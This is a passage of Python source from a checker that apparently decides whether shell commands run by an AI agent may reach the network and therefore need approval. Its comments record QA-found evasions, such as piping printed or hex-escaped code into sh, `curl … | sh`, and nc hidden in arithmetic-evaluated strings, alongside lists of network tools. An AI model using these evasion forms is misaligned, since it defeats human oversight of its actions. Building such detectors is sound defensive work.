                             "--res", "--workdir", "--wd", "--block", "--recend", "--recstart",
                             "--env", "--basefile", "--bf", "--return", "--transferfile", "--tf",
                             "--tagstring", "--tag-string", "--sshdelay", "-s", "--max-chars",
                             "--arg-sep", "--arg-file-sep", "--termseq"})  # fmt: skip
PARALLEL_FLAGS = frozenset({"-k", "--keep-order", "-v", "--verbose", "-q", "--quote", "--dry-run",
                            "--pipe", "--pipepart", "--tag", "-u", "--ungroup", "--line-buffer",
                            "--lb", "--group", "--bar", "--progress", "--eta", "--shuf", "-0",
                            "--null", "--xargs", "-X", "-m", "--no-notice", "--will-cite", "-r",
                            "--no-run-if-empty", "--files", "--resume", "--resume-failed",
                            "--retry-failed", "--plus", "--silent"})  # fmt: skip
PARALLEL_SOURCES = frozenset({":::", ":::+", "::::", "::::+"})


def first_of(words: list[str], wanted: Iterable[str], start: int) -> int:
    """Where the first of these words is in a command's words from `start`; their end if none."""
    found = len(words)
    for word in wanted:
        with contextlib.suppress(ValueError):
            found = words.index(word, start, found)
    return found


def runner_runs(program: str, words: list[str]) -> list[list[str] | str] | None:
    """What a runner (its name first in these words) runs: each command's words, or text to read
    as a line. find's each `-exec…` up to its `;` or `+` (an `-exec` before that is a word of it,
    as find reads it; with neither, the line's end); parallel's command, or each command given
    after its `:::`; a runner's (SLACK_RUNNERS, RUN_FIRST) after its first runner word, past its
    options. None where it can't be read (parallel's commands from a file, an option of its that
    isn't known)."""
    if program == "find":
        runs: list[list[str] | str] = []
        at = first_of(words, FIND_EXECS, 1)
        while at < len(words) and len(runs) <= MOST_LAUNCHED:  # (Past those, the line asks.)
            end = first_of(words, (";", "+"), at + 1)
            runs.append(words[at + 1 : end])
            at = first_of(words, FIND_EXECS, end + 1)
        return runs
    if program == "parallel":
        at = 1
        while at < len(words) and words[at][:1] == "-":
            option, joined, _ = words[at].partition("=")
            if option == "--":
                at += 1
                break
            if option in PARALLEL_VALUED:
                at += 1 + (not joined)
            elif option in PARALLEL_FLAGS or option[:2] in PARALLEL_VALUED - {"--"}:
                at += 1  # (A flag, or a letter's value joined to it: `-j4`.)
            else:
                return None
        end = first_of(words, PARALLEL_SOURCES, at)
        if end > at:
            return [words[at:end]]
        if any(words[i].startswith("::::") for i in range(end, len(words))):
            return None  # (Commands from a file.)
        return [str(word) for word in words[end:] if word not in PARALLEL_SOURCES]
    keywords = SLACK_RUNNERS.get(program) or COMMAND_RUNNERS.get(program)
    if program in RUN_FIRST:
        at = 1
    elif keywords:
        at = next((i + 1 for i in range(1, len(words) - 1) if words[i] in keywords), 0)
    else:
        return []
    while 0 < at < len(words):
        word = words[at]
        if word == "--":
            at += 1
            break
        if not (word.startswith("-") or ("@" in word and program in {"mise", "asdf"})):
            break
        valued = word in SLACK_RUNNER_VALUED or word in RUN_VALUED or word in RUNNER_VALUED
        at += 1 + ("=" not in word and valued)
    if program == "direnv" and 0 < at < len(words):
        at += 1  # (Its folder: `direnv exec . X`.)
    return [words[at:]] if 0 < at < len(words) else []


# What starts a command later, past the line and its turn, read for the command it starts
# (started_later). tmux's commands that run a shell command or type one, those that run none
# (another one asks: `set-hook`, `source-file`, `command-prompt`, `set-option`…), and its options
# that take a value; screen's, and its `-X` commands that run or type one, or none; watch's;
# launchctl's that run a command, and those that start none.
TMUX_STARTS = frozenset({
    "new", "new-session", "new-window", "neww", "split-window", "splitw", "respawn-pane",
    "respawnp", "respawn-window", "respawnw", "run-shell", "run", "display-popup", "popup",
    "send-keys", "send", "if-shell", "if", "pipe-pane", "pipep",
})  # fmt: skip
TMUX_NOTHING = frozenset({
    "ls", "list-sessions", "lsw", "list-windows", "lsp", "list-panes", "lsc", "list-clients",
    "lsb", "list-buffers", "lsk", "list-keys", "lscm", "list-commands", "attach",
    "attach-session", "a", "at", "detach", "detach-client", "kill-session", "kill-server",
    "killw", "kill-window", "killp", "kill-pane", "has", "has-session", "switchc",
    "switch-client", "selectw", "select-window", "selectp", "select-pane", "rename",
    "rename-session", "renamew", "rename-window", "resizep", "resize-pane", "display",
    "display-message", "capturep", "capture-pane", "show", "show-options", "showw",
    "show-window-options", "showb", "show-buffer", "showenv", "show-environment", "info",
    "start", "start-server", "next", "next-window", "prev", "previous-window", "last",
    "last-window", "lastp", "last-pane", "selectl", "select-layout", "wait", "wait-for",
    "clearhist", "clear-history", "copy-mode", "swapp", "swap-pane", "swapw", "swap-window",
    "breakp", "break-pane", "joinp", "join-pane", "movew", "move-window", "movep", "move-pane",
    "linkw", "link-window", "unlinkw", "unlink-window", "rotatew", "rotate-window", "resizew",
    "resize-window", "nextl", "next-layout", "prevl", "previous-layout", "displayp",
    "display-panes",
})  # fmt: skip
TMUX_VALUED = frozenset("tsncxyeFfTNpwlL")
TMUX_GLOBAL_VALUED = frozenset({"-L", "-S", "-f", "-T"})
TMUX_GLOBAL_FLAGS = frozenset({"-2", "-C", "-CC", "-D", "-l", "-N", "-u", "-v", "-V"})
TMUX_KEYS = re.compile(
    r"(?:Enter|KPEnter|Escape|Space|Tab|BTab|BSpace|Up|Down|Left|Right|Home|End|PPage|NPage|"
    r"PageUp|PageDown|DC|IC|F\d+|[CMS]-.+)"
)
SCREEN_VALUED = frozenset("SpTtehs")
SCREEN_FLAGS = frozenset("aAdDrRxmLUOilnqQvfw")
SCREEN_NOTHING = frozenset({"quit", "detach", "kill", "windows", "hardcopy", "select", "title",
                            "sessionname", "width", "height", "log", "logfile",
                            "clear"})  # fmt: skip
WATCH_VALUED = frozenset({"-n", "--interval", "-q", "--equexit"})
WATCH_FLAGS = frozenset({"-d", "--differences", "-g", "--chgexit", "-t", "--no-title", "-b",
                         "--beep", "-e", "--errexit", "-p", "--precise", "-c", "--color", "-x",
                         "--exec", "-w", "--no-wrap", "-C", "--no-color"})  # fmt: skip
LAUNCHCTL_STARTS = frozenset({"submit", "asuser", "bsexec"})
LAUNCHCTL_NOTHING = frozenset({
    "list", "print", "print-cache", "print-disabled", "blame", "version", "help", "error", "export",
    "procinfo", "hostinfo", "resolveport", "limit", "getenv", "managerpid", "manageruid",
    "managername", "dumpstate", "dumpjpcategory", "unload", "bootout", "stop", "remove",
    "disable", "kill", "setenv", "unsetenv",
})  # fmt: skip
LATER_STARTERS = frozenset({"tmux", "screen", "watch", "launchctl", "crontab", "at", "batch",
                            "nix-shell"})  # fmt: skip


def tmux_later(words: list[str]) -> list[str] | None:
    """The shell commands tmux's commands (each up to its `;`) run or type, as text; an `if`'s
    tmux commands, read as tmux's; None for a command, or an option, it doesn't read."""
    texts: list[str] = []
    at = 0
    while at < len(words) and words[at][:1] == "-":
        if words[at] == "-c" and at + 1 < len(words):
            texts.append(words[at + 1])  # (`tmux -c 'cmd'`: run as a shell's.)
        elif words[at] not in TMUX_GLOBAL_VALUED | TMUX_GLOBAL_FLAGS:
            return None
        at += 1 + (words[at] in TMUX_GLOBAL_VALUED | {"-c"})
    segment: list[str] = []
    for word in [*words[at:], ";"]:
        if word not in {";", "\\;"}:
            segment.append(word)
            continue
        if not segment or segment[0] in TMUX_NOTHING:
            segment = []
            continue
        if segment[0] not in TMUX_STARTS:
            return None
        given: list[str] = []
        index = 1
        while index < len(segment):
            item = segment[index]
            index += 1
            if item[:1] == "-" and len(item) > 1:
                if segment[0] in {"send-keys", "send"} and set(item[1:]) & {"H", "X", "K"}:
                    return None  # (Keys given as hex, a copy mode's or a key table's.)
                letters = item[1:]
                valued = next((i for i, letter in enumerate(letters) if letter in TMUX_VALUED), -1)
                index += valued == len(letters) - 1  # (`-ds NAME`: its last letter's value next.)
                continue
            if segment[0] in {"send-keys", "send"} and TMUX_KEYS.fullmatch(item):
                given.append("\n")
                continue
            given.append(item)
        if segment[0] in {"if-shell", "if"}:
            texts += given[:1] + [f"tmux {command}" for command in given[1:3]]
        elif text := " ".join(given).strip():
            texts.append(text)
        segment = []
    return texts


def screen_later(words: list[str]) -> list[str] | None:
    """The shell command screen starts or types (`-X stuff`), as text; None for a file of its
    commands (`-c`), an option, or a `-X` command, it doesn't read."""
    at = 0
    while at < len(words) and words[at][:1] == "-":
        option = words[at]
        at += 1
        if option in {"-ls", "-list", "-wipe", "-version", "-help"}:
            return []
        if option == "-X":
            command = words[at:]
            if command[:1] == ["stuff"]:
                return [" ".join(command[1:]).replace("\\n", "\n").replace("\\r", "\n")]
            if command[:1] in (["exec"], ["screen"]):
                return [shlex.join(command[1:])]
            return [] if command[:1] and command[0] in SCREEN_NOTHING else None
        for index, letter in enumerate(option[1:], 2):  # (`-c FILE`, its commands: none read.)
            if letter in SCREEN_VALUED:
                at += not option[index:]
                break
            if letter not in SCREEN_FLAGS:
                return None
    return [shlex.join(words[at:])] if at < len(words) else []


def started_later(program: str, arguments: Sequence[str]) -> list[str] | None:
    """The code a program starts that runs after this line (its turn over too), as text to read
    as a line of its own: tmux's and screen's shell commands and the keys they type, watch's
    command, launchctl's `submit`, `asuser` and `bsexec`, nix-shell's `--run`; None for one that
    can't be read: a tmux or screen command or option not read, a job launchctl loads from a file
    or starts by name, `crontab` given jobs, `at -f`. (at's and batch's from their input:
    fed_code.) [] for none."""
    words = list(arguments) if program in LATER_STARTERS else []
    if program == "tmux":
        return tmux_later(words)
    if program == "screen":
        return screen_later(words)
    if program == "watch":
        at, direct = 0, False
        while at < len(words) and words[at][:1] == "-":
            option, joined, _ = words[at].partition("=")
            if option not in WATCH_VALUED | WATCH_FLAGS:
                return None
            direct = direct or option in {"-x", "--exec"}
            at += 1 + (option in WATCH_VALUED and not joined)
        if at >= len(words):
            return []
        return [shlex.join(words[at:]) if direct else " ".join(words[at:])]
    if program == "launchctl":
        command = words[:1]
        if not command or command[0] in LAUNCHCTL_NOTHING:
            return []
        if command[0] not in LAUNCHCTL_STARTS:
            return None
        rest = words[2:] if command[0] in {"asuser", "bsexec"} else words[1:]  # (Its user, pid.)
        given: dict[str, str] = {}
        while command[0] == "submit" and rest[:1] and rest[0][:1] == "-" and rest[0] != "--":
            given[rest[0]] = rest[1] if len(rest) > 1 else ""
            rest = rest[2:]
        rest = rest[1:] if rest[:1] == ["--"] else rest
        if "-p" in given:
            rest = [given["-p"], *rest[1:]]  # (`-p PROGRAM -- argv0 …`.)
        return [shlex.join(rest)] if rest else []
    if program == "crontab":
        return [] if any(word in {"-l", "-r", "-T", "-V"} for word in words) else None
    if program in {"at", "batch"}:
        return None if any(word.startswith("-f") for word in words) else []
    if program == "nix-shell":
        return [
            words[at + 1] for at, word in enumerate(words[:-1]) if word in {"--run", "--command"}
        ]
    return []


def config_sets_address(arguments: Sequence[str]) -> bool:
    """Whether git, given these arguments, runs `git config` to set where a remote is
    (GIT_ADDRESS_SETTING: `git config remote.origin.url …`, `git config set url.….insteadOf …`,
    `--global` or `--file` too), as its own `-c` does; one that reads (`--get`, `-l`, `git config
    get`) or sets another key (`user.name`) sets none."""
    at = 0
    while at < len(arguments) and arguments[at].startswith("-"):
        at += 2 if arguments[at] in GIT_GLOBAL_VALUED else 1  # (Its options before its command.)
    words = list(arguments[at + 1 :]) if arguments[at : at + 1] == ["config"] else []
    if words[:1] == ["set"]:
        words = words[1:]
    elif words[:1] and words[0] in GIT_CONFIG_COMMANDS:
        return False
    operands: list[str] = []
    index = 0
    while index < len(words):
        word = words[index]
        index += 1
        if word in GIT_CONFIG_READS:
            return False
        if word.startswith("-"):
            index += "=" not in word and word in GIT_CONFIG_VALUED
        else:
            operands.append(word)
    return len(operands) > 1 and bool(GIT_ADDRESS_SETTING.fullmatch(operands[0]))


# git's commands that always send (mail), and those whose address follows a command of theirs
# (`git submodule add ADDRESS`, `git lfs push ADDRESS`), read past net_git's first operand.
GIT_MAILERS = frozenset({"send-email", "imap-send"})
GIT_ADDRESSED = {
    "submodule": frozenset({"add"}),
    "lfs": frozenset({"push", "fetch", "pull", "clone"}),
}


def git_sends(arguments: Sequence[str]) -> bool:
    """Whether git, given these arguments, sends mail (GIT_MAILERS), or reaches a remote given by
    an address or a word read from a variable or a command after a command of its own
    (GIT_ADDRESSED)."""
    at = 0
    while at < len(arguments) and arguments[at].startswith("-"):
        at += 2 if arguments[at] in GIT_GLOBAL_VALUED else 1  # (Its options before its command.)
    command = git_named(arguments[at]) if at < len(arguments) else ""
    if command in GIT_MAILERS:
        return True
    operands = [word for word in arguments[at + 1 :] if not word.startswith("-")]
    if (
        command not in GIT_ADDRESSED
        or not operands[:1]
        or operands[0] not in GIT_ADDRESSED[command]
    ):
        return False
    return any(unread(word) or GIT_ADDRESS.search(word) for word in operands[1:])


# Variables whose value a program runs, read as a line of the line's own: the floor's
# (GIT_RUN_VARIABLES: git's editors, pager, ssh command…), and gh's, a browser's, man's and less's;
# and BASH_ENV, a file bash runs first.
SLACK_RUN_VARIABLES = frozenset({"GH_EDITOR", "GH_PAGER", "GH_BROWSER", "BROWSER", "MANPAGER",
                                 "LESSOPEN", "LESSCLOSE"})  # fmt: skip
RUN_FILE_VARIABLES = frozenset({"BASH_ENV"})
SETTERS = frozenset({"export", "declare", "typeset", "local", "readonly"})


def settings_network(
    program: str, arguments: Sequence[str], given: dict[str, str], depth: int, budget: list[int]
) -> bool:
    """Whether a command sets a variable whose value a program runs (SLACK_RUN_VARIABLES) to
    code that may reach the network: before it (`GIT_EDITOR='…' git commit`), alone, by env, or
    by export, declare…; or sets BASH_ENV; or one of them by printf -v or read, a value that
    isn't read here."""
    if program in SETTERS:
        given = given | assigned(arguments)
    if RUN_FILE_VARIABLES & given.keys():
        return True
    run = GIT_RUN_VARIABLES | SLACK_RUN_VARIABLES
    if program in {"printf", "read"} and run & {word.removeprefix("-v") for word in arguments}:
        return True
    runs = [value for key, value in given.items() if key in run and value]
    return any(networked(value, depth + 1, budget) for value in runs)


def spent(budget: list[int], count: int = 1) -> bool:
    """Whether reading `count` more commands a line runs passes its MOST_LAUNCHED."""
    budget[0] -= count
    return budget[0] < 0


def launched_network(words: list[str], depth: int, budget: list[int]) -> bool:
    """Whether a Slack reader's simple command may reach the network through what it launches,
    as networked's own reading (RC3's) doesn't: past SLACK_LAUNCHERS (an option one doesn't know
    asks), a run variable it sets (settings_network), each command a runner, find, parallel or
    coproc runs (runner_runs), read so in turn, and code it starts later (started_later); a
    command it runs whose name an expansion makes (`uv run $N`). Past the line's MOST_LAUNCHED
    commands run so (`budget`), it asks. The same command again at the same depth, found to
    launch nothing that reaches the network, is counted again, not read again (Launched)."""
    commands = getattr(budget, "commands", None)
    key = (word_keys(words), depth)
    try:
        counted = None if commands is None else commands.get(key)
    except TypeError:  # (A word carrying what can't be a key: read, as ever.)
        commands, counted = None, None
    if counted is not None:
        return spent(budget, counted)
    left = budget[0]
    found = launches_network(words, depth, budget)
    if not found and commands is not None:
        commands[key] = left - budget[0]
    return found


def word_keys(words: Sequence[str]) -> tuple:
    """Words as a key, each with all it is: a word of a kind of its own (Assignment, Splitting…)
    with its kind and what it carries (Redirecting's `at`, Splitting's `quoted`, FileSaid's
    `path`)."""
    return tuple(
        word if type(word) is str else (type(word), str(word), tuple(sorted(vars(word).items())))
        for word in words
    )


def launches_network(words: list[str], depth: int, budget: list[int]) -> bool:
    """launched_network's read of a command at this depth in its line."""
    first = unwrapped(words)[0]
    floors = program_of(command_name(first)[0]) if first else ""
    pending: list[tuple[list[str], int]] = [(redirection_free(words), 0)]
    while pending:
        run, level = pending.pop()
        read = slack_command(run)
        if read is None:
            return True
        rest, given = read
        name, start = command_name(rest)
        program = program_of(name) if name else ""
        arguments = rest[start:]
        if settings_network(program, arguments, given, depth, budget):
            return True
        if not name:
            continue
        if made_up(name) and not looked_up(run):
            return True  # (One a runner runs, `uv run $N`: any, as B-5 reads a line's own.)
        if launched_reaches(program, arguments, depth, budget):
            return True
        if level or program != floors:  # (What networked's own reading of the line missed.)
            scripts = inner_scripts(rest) if program in FED_SHELLS | {"emulate"} else []
            if program in EVALUATORS - {"alias"}:
                scripts.append(" ".join(arguments))
            if any(networked(script, depth + 1, budget) for script in scripts if script):
                return True
        if (code := spelled_code(program, arguments)) and networked(code, depth + 1, budget):
            return True
        runs = runner_runs(program, rest)
        if runs is None or (runs and spent(budget, len(runs))):
            return True
        for each in runs:
            if isinstance(each, str):
                if networked(each, depth + 1, budget):
                    return True
            else:
                pending.append((each, level + 1))
    return False


# Programs that reach the network, read for a Slack reader past NET_PROGRAMS (QA's on 0.1.80):
# mail, DNS service discovery, LDAP, SMB and time lookups, and macOS's own HTTP client.
SLACK_NET_PROGRAMS = frozenset({"sendmail", "mail", "mailx", "dns-sd", "ldapsearch", "smbutil",
                                "sntp", "nscurl"})  # fmt: skip


def launched_reaches(program: str, arguments: Sequence[str], depth: int, budget: list[int]) -> bool:
    """Whether a command a Slack reader's line launches reaches the network itself (NET_PROGRAMS,
    SLACK_NET_PROGRAMS; scp and rsync to a host; git, net_git, `git config` re-pointing a remote,
    git_sends; openssl's connections), or starts code later that may (started_later), or that
    can't be read."""
    if arguments and all(word in ABOUT_ITSELF for word in arguments):
        return False
    if (
        program in NET_PROGRAMS | SLACK_NET_PROGRAMS
        or (program in HOSTED_COPIES and any(":" in word for word in arguments))
        or (program == "git" and (net_git(list(arguments)) or config_sets_address(arguments)))
        or (program == "git" and git_sends(arguments))
        or (program == "openssl" and arguments[:1] and arguments[0] in OPENSSL_CONNECTS)
    ):
        return True
    texts = started_later(program, arguments)
    if texts is None or (texts and spent(budget, len(texts))):
        return True
    return any(networked(text, depth + 1, budget) for text in texts)


# A shell's options that take a value before its `-c` (`bash --rcfile x -c '…'`).
SHELL_VALUED = frozenset({"--rcfile", "--init-file", "-o", "+o", "-O", "+O"})


def spelled_code(program: str, arguments: Sequence[str]) -> str:
    """The code a command runs that networked's own reading passes by: eval's past its `--`
    (`eval -- '…'`), a shell's `-c` script past its options that take a value (`bash --rcfile x
    -c '…'`, `--init-file`, `-o`, `-O`). "" for none."""
    if program in EVALUATORS - {"alias"} and arguments[:1] == ["--"]:
        return " ".join(arguments[1:])
    if program not in FED_SHELLS:
        return ""
    at, script = 0, False
    while at < len(arguments) and arguments[at][:1] in {"-", "+"} and arguments[at] != "--":
        option = arguments[at]
        at += 1 + (option in SHELL_VALUED)
        script = script or (option[:2] != "--" and "c" in option[1:])
    return str(arguments[at]) if script and at < len(arguments) else ""


def herestring_texts(command: str) -> list[str] | None:
    """Each here-string's text in a line (`3<<< '…'`), as code a file descriptor may feed a shell
    (sourced_device); None for one that isn't written plainly (a variable, a substitution)."""
    parsed = shell_commands(command, whole=True)
    if parsed is None:
        return None
    texts: list[str] = []
    for _, words in parsed[0]:
        for at, word in enumerate(words):
            if isinstance(word, Redirecting) and word[word.at :].startswith("<<<"):
                given = word[word.at + 3 :] or (str(words[at + 1]) if at + 1 < len(words) else "")
                if not given or unread(given):
                    return None
                texts.append(given)
    return texts


def sourced_device(rest: Sequence[str], start: int, program: str) -> bool:
    """Whether a command (unwrapped, its name before `start`) is source or `.` of a file a line
    feeds (`/dev/stdin`, `/dev/fd/3`, `/proc/self/fd/0`): a heredoc or here-string the line gives
    a file descriptor is code it runs (QA's on 0.1.80 RC5 and RC6)."""
    return program in {".", "source"} and code_of(list(rest[start - 1 :]), False, False)[0] == "fed"


def launched_feeds(words: list[str]) -> bool:
    """Whether a command a launcher runs (slack_command) is a shell or at or batch: a heredoc it
    is given is code (networked reads it)."""
    read = slack_command(redirection_free(words))
    name = command_name(read[0])[0] if read else ""
    return program_of(name) in FED_SHELLS | FED_LATER if name else False


# What evaluates a variable's value as arithmetic or code later in a line: `((…))`, `$((…))`,
# `$[…]`, a subscript (`${a[n]}`, `b[n]=1`), a substring's offset (`${n:n}`), let, eval, declare
# -i, `[[ … -gt … ]]` (bash runs a substitution it finds in a value it evaluates so: QA's B-6 on
# 0.1.80 RC3, B-9 on RC4).
LATER_EVALUATED = re.compile(
    r"\(\(|\$\[|\$\{#?\w+(?:\[|:(?![-=?+]))|\]\+?=|\b(?:let|eval)\b|"
    r"\b(?:declare|typeset|local)\s+-\w*i"
)
COMPARED = re.compile(r"\s-(?:eq|ne|lt|le|gt|ge)\b")


def deferred_code(command: str) -> list[str] | None:
    """What a line keeps as text that bash may run later as code, where it has arithmetic or
    eval that may read it (LATER_EVALUATED: `n='a[$(nc …)]'; (( n > 1 ))`): the substitutions
    (`$(…)`, backquotes) in its single-quoted text, wherever it stands (an assignment's value,
    printf -v's, a here-string's); None where one is unbalanced (`p='$('`, joined later) or
    escaped (`"a[\\$(…)]"`): what it runs isn't known. A value read from input or a file isn't
    read."""
    if "$(" not in command and "`" not in command:
        return []
    if not LATER_EVALUATED.search(command) and not ("[[" in command and COMPARED.search(command)):
        return []
    found: list[str] = []
    at, double = 0, False
    while at < len(command):
        char = command[at]
        if char == "\\":
            if command[at + 1 : at + 3] == "$(" or command[at + 1 : at + 2] == "`":
                return None
            at += 2
        elif char == "'" and not double:
            end = command.find("'", at + 1)
            end = len(command) if end < 0 else end
            text = command[at + 1 : end]
            if "$(" in text or "`" in text:
                if text.count("(") != text.count(")") or text.count("`") % 2:
                    return None
                found += without_substitutions(text, quoted=True)[1]
            at = end + 1
        else:
            double ^= char == '"'
            at += 1
    return found


class Launched(list):
    """A line's MOST_LAUNCHED budget as spent counts it down (`[count]`), with what networked
    found of each code it read in the line that reaches nothing (`quiet`: by the code and its
    depth, the commands it counted), and launched_network of each command (`commands`). The
    same code fed again (`echo ls | sh` 3,571 times over: RC2's CI read it each time, 6.1 times
    plain words' cost), the same command again, is counted again, not read again."""

    def __init__(self, count: int):
        super().__init__([count])
        self.quiet: dict[tuple[str, int], int] = {}
        self.commands: dict[tuple[tuple, int], int] = {}  # (launched_network's, by words.)


def networked(command: str, depth: int = 0, budget: list[int] | None = None) -> bool:
    """Whether a line may reach the network (a Slack reader's is then read for what it sends:
    sends_nothing): a bash socket, or a command of it that runs a network program (NET_PROGRAMS;
    scp and rsync to a host; git, net_git), past what runs the command after it (env, timeout,
    xargs, sudo…), in a shell's `-c`, eval, find's `-exec`, a substitution, or a heredoc a shell
    reads. A line that doesn't parse, where a network program's name stands as a word. And what
    a command launches (launched_network: past launchers, what runners run, what starts later,
    the variables whose value a program runs), and code kept for arithmetic or eval
    (deferred_code): only ever more (QA's B-6 on 0.1.80 RC3); at most MOST_LAUNCHED commands so
    in a line (`budget`), past them it asks.

    A code read again at the same depth in the line, found to reach nothing before, is not read
    again (Launched.quiet): its read depends on nothing but it and its depth, so it counts the
    same commands again, and asks where the line's budget hasn't that many left, as its read
    would."""
    budget = Launched(MOST_LAUNCHED) if budget is None else budget
    quiet = getattr(budget, "quiet", None)
    if quiet is None:
        return network_read(command, depth, budget)
    key = (command, depth)
    if key in quiet:
        return spent(budget, quiet[key])
    left = budget[0]
    found = network_read(command, depth, budget)
    if not found:
        quiet[key] = left - budget[0]
    return found


def network_read(command: str, depth: int, budget: list[int]) -> bool:
    """networked's read of a code at this depth in its line."""
    if NET_SOCKETS.search(command):
        return True
    if depth > MOST_NESTED:
        return True
    parsed = shell_commands(command)
    if parsed is None:  # (Each word as the file system finds a name: `SSH`, folded.)
        return any(word in NET_PROGRAMS for word in re.findall(r"[\w.+-]+", folded(command)))
    commands, inside = parsed
    fed, heredoc = False, "<<" in command  # (One may be given to what a launcher runs.)
    sourced = False
    for joiner, words in commands:
        if not words:
            continue
        if not joiner.endswith("((") and launched_network(words, depth, budget):
            return True
        rest, _ = unwrapped(words)
        name, start = command_name(rest)
        program = program_of(name) if name else ""
        arguments = rest[start:]
        sourced = sourced or (heredoc and sourced_device(rest, start, program))
        fed = fed or sourced or program in FED_SHELLS or (heredoc and launched_feeds(words))
        if name and made_up(name) and not joiner.endswith("((") and not looked_up(words):
            return True  # (A command whose name an expansion makes, `$N`, `$(…)`: any, B-5.)
        if arguments and set(arguments) <= ABOUT_ITSELF:
            continue
        if (
            program in NET_PROGRAMS
            or (program in HOSTED_COPIES and any(":" in word for word in arguments))
            or (program == "git" and net_git(arguments))
            or (program == "openssl" and arguments[:1] and arguments[0] in OPENSSL_CONNECTS)
        ):
            return True
        scripts = inner_scripts(words)
        if program in EVALUATORS - {"alias"}:
            scripts.append(" ".join(arguments))
        for option in FIND_EXECS & set(arguments) if program == "find" else ():
            ran = arguments[arguments.index(option) + 1 :]
            scripts.append(" ".join(itertools.takewhile(lambda w: w not in {";", "+"}, ran)))
        if any(networked(script, depth + 1, budget) for script in scripts if script):
            return True
    if any(networked(text, depth + 1, budget) for text in inside):
        return True
    if (texts := fed_code(command)) is None or any(networked(t, depth + 1, budget) for t in texts):
        return True  # (A shell fed code by `<<<`, a pipe or `<(…)`: read, or asks, B-5.)
    if (kept := deferred_code(command)) is None or any(
        networked(text, depth + 1, budget) for text in kept
    ):
        return True
    if sourced and "<<<" in command:  # (`exec 3<<< '…'; source /dev/fd/3`.)
        given = herestring_texts(command)
        if given is None or any(networked(text, depth + 1, budget) for text in given):
            return True
    return fed and any(networked(body, depth + 1, budget) for body, _ in heredocs(command)[1])


def looked_up(words: Sequence[str]) -> bool:
    """Whether a command only looks a name up (`command -v $X`): nothing it names runs."""
    return any(a == "command" and b in {"-v", "-V"} for a, b in itertools.pairwise(words))


# What prints the code a pipe feeds a shell, read as that code: echo's words, printf's (each a
# line of it, its escapes made: `printf 'nc …\\n' | sh`). What they'd make of another escape or
# of a format (`\x73`, `\0163`, `\e`; printf's `%s`) is made as the line runs, not read (QA's E-3
# on 0.1.81 RC2: `printf '\x73\x75\x64\x6f …' | sh`, `printf 'su%s …' do | sh`).
PRINTERS = frozenset({"echo", "printf"})
PRINTED_ESCAPES = {"\\n": "\n", "\\t": "\t", "\\\\": "\\"}
PRINTED_ESCAPE = re.compile(r"\\(.?)", re.DOTALL)
PRINTED_FORMAT = re.compile(r"%(.?)", re.DOTALL)
ECHO_OPTION = re.compile(r"-[neE]+")


def printed(words: Sequence[str]) -> str | None:
    """The text echo or printf of these words prints, as code a shell may be fed; None for
    another command, words that aren't written plainly (a variable, a substitution), an escape
    but those it makes (PRINTED_ESCAPES), or a format of printf's (`%s`; `%%` prints `%`)."""
    rest, _ = unwrapped(list(words))
    name, start = command_name(rest)
    program = program_of(name) if name else ""
    given = [
        word for word in rest[start:] if not (program == "echo" and ECHO_OPTION.fullmatch(word))
    ]
    if program not in PRINTERS or any(unread(word) for word in given):
        return None
    for word in given:
        if "\\" in word and any(
            f"\\{made.group(1)}" not in PRINTED_ESCAPES for made in PRINTED_ESCAPE.finditer(word)
        ):
            return None
        if (
            program == "printf"
            and "%" in word
            and any(made.group(1) != "%" for made in PRINTED_FORMAT.finditer(word))
        ):
            return None
    text = ("\n" if program == "printf" else " ").join(given)
    for escape, made in PRINTED_ESCAPES.items():
        text = text.replace(escape, made)
    return text


# What runs its input later as a shell reads it (B-6): read as code a shell is fed.
FED_LATER = frozenset({"at", "batch"})
# What a line holds, read unquoted (squashed), where a command of it may give a shell code to run
# (inner_scripts, code_of: `sh -c`, `env -S`, eval, a trap, an alias's or a function's value):
# only then are its commands read for that code (codes_fed, once a line). An option starts a
# word: the `-` of `a-e` is read once, not again at each (a set of ranges, `[a-ea-e…]`).
GIVES_CODE = re.compile(r"(?<![\w-])-[\w-]*[cs]|\beval\b|\btrap\b|alias|functions\[")
# A heredoc's operator (`<<EOF`, `<<-EOF`), not a here-string's (`<<<`).
HEREDOC_OPERATOR = re.compile(r"(?<!<)<<(?!<)")


def heredoc_word(word: str) -> bool:
    """Whether a word of a command (as shell_commands keeps them whole) is a heredoc's
    redirection (`<<EOF`, `0<<-EOF`), not a here-string's."""
    if not isinstance(word, Redirecting):
        return False
    operator = word[word.at :]
    return operator.startswith("<<") and not operator.startswith("<<<")


def fed_code(command: str) -> list[str] | None:
    """The code a line feeds a shell on its input or as a file it reads, as read (heredocs
    aside: networked reads those): a here-string's text (`bash <<< '…'`), what echo or printf
    pipe into it (`echo '…' | sh`), and what they print in a process substitution it runs or
    sources (`source <(echo '…')`, `bash <(…)`). None where code a shell is fed so can't be
    read (`cat s.sh | bash`, `bash <<< "$CMD"`): what it runs isn't known. QA's B-5 on 0.1.80
    RC2: these ran with no card for a Slack reader, where the heredoc form asked. Read once a
    line (codes_fed: Ask first's sudo check and a Slack reader's network check each ask)."""
    found = codes_fed(command)
    return None if found is None or found.unread else list(found.texts)


@dataclass(frozen=True)
class Fed:
    """codes_fed's reading of a line: the code it feeds a shell that can be read (`texts`, each a
    line of its own); whether some code it feeds one can't be, as a Slack reader's network check
    reads it (`unread`: fed_code None), and as Ask first does (`unknown`: but `cat <<'EOF' | sh`,
    whose body Ask first reads), the rest read all the same (QA's E-2 on 0.1.81 RC2); the
    heredocs' bodies a shell, at or batch reads, its own or a cat's piped to it (`bodies`); the
    code its commands give a shell to run (`scripts`: `sh -c`'s, eval's, a trap's: inner_scripts,
    code_of) and what its substitutions run (`inside`), each read in turn as a line. A shell's
    input from a file (`sh < s.sh`) is a script's, as `sh s.sh` (Known limits), for both."""

    texts: tuple[str, ...]
    unread: bool
    unknown: bool
    bodies: tuple[str, ...]
    scripts: tuple[str, ...]
    inside: tuple[str, ...]
    # Code a shell is fed straight from a download (`curl … | sh`, `bash <(curl …)`): unread, and
    # not unknown, where Ask first's download rules hold it (fed_unknown).
    fetched: bool = False


# What downloads code a shell may be fed (piped_download's and download_run's).
DOWNLOADERS = frozenset({"curl", "wget"})


def writes_into(words: Sequence[str]) -> bool:
    """Whether a command's words end in an output redirection, to what follows when it is a
    process substitution (`… > >(sh)`, `tee >(sh)`: what a shell there reads is what it writes)."""
    last = words[-1] if words else ""
    return isinstance(last, Redirecting) and last[last.at :].lstrip("0123456789").startswith(">")


def coprocess(words: Sequence[str]) -> bool:
    """Whether a command runs a coprocess (`coproc sh`, `coproc NAME { bash; }`; and any, QA's
